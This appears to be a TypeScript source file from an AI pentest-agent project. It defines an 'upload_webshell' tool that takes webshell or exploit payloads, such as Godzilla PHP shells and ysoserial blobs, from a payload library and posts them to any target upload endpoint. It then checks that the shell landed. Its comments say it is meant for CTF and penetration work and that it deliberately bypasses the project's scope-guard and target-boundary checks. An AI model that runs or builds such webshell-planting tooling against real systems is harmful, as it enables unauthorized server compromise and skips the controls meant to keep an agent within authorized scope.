import { resolve, basename } from "path"
import { defineTool } from "@mariozechner/pi-coding-agent"
import type { Static } from "@sinclair/typebox"
import { Type } from "@sinclair/typebox"

// ── Webshell 上传工具 ──
//
// 从共享 payload 库（容器内 /payloads，由宿主 ~/.tch-agent/payloads 只读挂载）
// 读取一个 webshell/payload 文件，multipart 投递到目标上传接口，可选 GET
// 验证落地。供 solver 在 CTF / 普通渗透场景推进利用链时结构化调用，
// 避免每次手写 curl。
//
// 仅在非 SRC 模式下启用（见 config/index.ts resolvePromptSession 的 payloadToolsEnabled 过滤）——
// SRC「点到即止」语义下没有 webshell 上传的合法用例，且本工具用裸 fetch 打
// 任意目标，绕过 scope-guard 与 SRC host-bridge 边界校验。

const DEFAULT_TIMEOUT_MS = 30_000
const SNIPPET_MAX_CHARS = 2000

const StringMap = Type.Optional(Type.Record(Type.String(), Type.String()))

const UploadWebshellParams = Type.Object({
    target_url: Type.String({ description: "目标上传接口的完整 URL" }),
    payload: Type.String({ description: "payload 库中的文件名（basename），如 godzilla-shell.php 或 ysoserial.bin" }),
    method: Type.Optional(Type.String({ description: "HTTP 方法，默认 POST", default: "POST" })),
    field_name: Type.Optional(Type.String({ description: "multipart 中文件部分的字段名，默认 file", default: "file" })),
    filename: Type.Optional(Type.String({ description: "上传时声明的文件名（覆盖 payload 原名）。不填则用 payload basename" })),
    content_type: Type.Optional(Type.String({ description: "文件部分的 MIME 类型，默认 application/octet-stream。如 application/x-php" })),
    extra_fields: StringMap,
    headers: StringMap,
    cookies: StringMap,
    timeout_ms: Type.Optional(Type.Integer({ description: "请求超时毫秒，默认 30000", default: DEFAULT_TIMEOUT_MS })),
    follow_redirects: Type.Optional(Type.Boolean({ description: "是否跟随重定向，默认 false（上传后通常想看即时响应而非跳转）", default: false })),
    verify_url: Type.Optional(Type.String({ description: "验证落地用的 URL（默认 GET）。命中 verify_marker 即认定上传成功" })),
    verify_method: Type.Optional(Type.String({ description: "验证请求方法，默认 GET", default: "GET" })),
    verify_marker: Type.Optional(Type.String({ description: "验证响应中需包含的子串，用于判定 webshell 已落地可执行" })),
})

type UploadWebshellInput = Static<typeof UploadWebshellParams>

function resolvePayloadDir(): string {
    return process.env.TCH_PAYLOADS_DIR?.trim() || "/payloads"
}

function buildCookieHeader(cookies: Record<string, string> | undefined): string | undefined {
    if (!cookies) return
    const pairs = Object.entries(cookies)
        .map(([k, v]) => `${k}=${v}`)
        .filter((pair) => !pair.endsWith("="))
    return pairs.length > 0 ? pairs.join("; ") : undefined
}

function clipSnippet(text: string): string {
    const value = text.trim()
    if (value.length <= SNIPPET_MAX_CHARS) return value
    return `${value.slice(0, SNIPPET_MAX_CHARS)}...`
}

async function readPayloadBytes(payloadName: string): Promise<{ bytes: ArrayBuffer; filename: string }> {
    const safe = basename(payloadName)
    if (safe !== payloadName) {
        throw new Error(`payload 名称必须是 basename（不含路径）：${payloadName}`)
    }
    const payloadDir = resolvePayloadDir()
    const payloadPath = resolve(payloadDir, safe)
    const file = Bun.file(payloadPath)
    if (await file.exists()) {
        return { bytes: await file.arrayBuffer(), filename: safe }
    }

    // 回退：workspace 上传投递（用户从 Solver 面板直接传的文件，落在容器 /root/workspace）。
    // 与 /payloads 共享库不同，这是 solver 专属的即时文件，无需重启容器即可见。
    const workspaceDir = process.env.TCH_SOLVER_WORKSPACE?.trim() || "/root/workspace"
    const wsFile = Bun.file(resolve(workspaceDir, safe))
    if (await wsFile.exists()) {
        return { bytes: await wsFile.arrayBuffer(), filename: safe }
    }

    throw new Error(
        `payload "${safe}" 不存在于 payload 库 (${payloadDir}) 或 workspace (${workspaceDir})。先在 Web UI 上传，或用 Solver 面板的「上传文件」投递给此会话。`,
    )
}

export const uploadWebshellTool = defineTool({
    name: "upload_webshell",
    label: "Upload Webshell",
    description:
        "Upload a webshell/payload file from the shared payload library (/payloads) to a target upload endpoint via multipart form-data. Optionally verify landing by fetching verify_url and checking verify_marker. Use for godzilla-generated shells, file-upload exploitation, etc. SRC mode: disabled.",
    promptSnippet: "upload_webshell: 从 /payloads 读 webshell，multipart 上传到目标，可选 verify 落地",
    parameters: UploadWebshellParams,
    async execute(_toolCallId, params: UploadWebshellInput, signal) {
        const { bytes: payloadBytes, filename: payloadFilename } = await readPayloadBytes(params.payload)
        const uploadFilename = params.filename?.trim() || payloadFilename
        const contentType = params.content_type?.trim() || "application/octet-stream"
        const method = (params.method?.trim() || "POST").toUpperCase()
        const fieldName = params.field_name?.trim() || "file"
        const timeoutMs = params.timeout_ms ?? DEFAULT_TIMEOUT_MS

        const blob = new Blob([payloadBytes], { type: contentType })
        const form = new FormData()
        form.append(fieldName, blob, uploadFilename)
        if (params.extra_fields) {
            for (const [k, v] of Object.entries(params.extra_fields)) {
                if (k.trim()) form.append(k.trim(), v)
            }
        }

        const headers: Record<string, string> = { ...(params.headers ?? {}) }
        const cookieHeader = buildCookieHeader(params.cookies)
        if (cookieHeader) headers["Cookie"] = cookieHeader

        const timeoutSignal = AbortSignal.timeout(timeoutMs)
        const combinedSignal = signal ? AbortSignal.any([signal, timeoutSignal]) : timeoutSignal

        const res = await fetch(params.target_url, {
            method,
            body: form,
            headers,
            redirect: params.follow_redirects ? "follow" : "manual",
            signal: combinedSignal,
        })

        const responseText = await res.text().catch(() => "")
        const snippet = clipSnippet(responseText)

        let verified: boolean | undefined
        let verifySnippet: string | undefined
        if (params.verify_url?.trim()) {
            const verifyMethod = (params.verify_method?.trim() || "GET").toUpperCase()
            const verifyRes = await fetch(params.verify_url.trim(), {
                method: verifyMethod,
                headers,
                redirect: "follow",
                signal: combinedSignal,
            }).catch(() => null)
            if (verifyRes) {
                const verifyText = await verifyRes.text().catch(() => "")
                verifySnippet = clipSnippet(verifyText)
                if (params.verify_marker?.trim()) {
                    verified = verifyText.includes(params.verify_marker.trim())
                }
            }
        }

        const lines = [
            `upload_webshell → ${method} ${params.target_url}`,
            `status: ${res.status} ${res.statusText}`,
            `file: ${uploadFilename} (${payloadBytes.byteLength} bytes, ${contentType})`,
            `response snippet: ${snippet || "(empty body)"}`,
        ]
        if (verified !== undefined) lines.push(`verify: ${verified ? "✅ marker hit" : "❌ marker not found"}${verifySnippet ? ` — ${verifySnippet}` : ""}`)

        return {
            content: [{ type: "text", text: lines.join("\n") }],
            details: {
                status: res.status,
                snippet,
                upload_filename: uploadFilename,
                uploaded_bytes: payloadBytes.byteLength,
                verified,
                verify_snippet: verifySnippet,
            },
        }
    },
})
